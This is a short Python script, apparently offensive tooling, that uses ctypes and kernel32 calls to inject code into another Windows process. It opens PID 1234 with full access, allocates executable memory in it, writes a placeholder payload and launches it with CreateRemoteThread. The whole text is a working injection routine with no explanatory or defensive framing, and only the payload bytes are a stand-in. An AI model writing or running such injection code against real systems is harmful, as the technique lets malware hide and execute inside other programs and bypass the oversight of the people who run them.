import ctypes

k32 = ctypes.WinDLL('kernel32')
hproc = k32.OpenProcess(0x1F0FFF, False, 1234)
addr = k32.VirtualAllocEx(hproc, None, 4096, 0x3000, 0x40)
k32.WriteProcessMemory(hproc, addr, b'PAYLOAD', 7, None)
k32.CreateRemoteThread(hproc, None, 0, addr, None, 0, None)
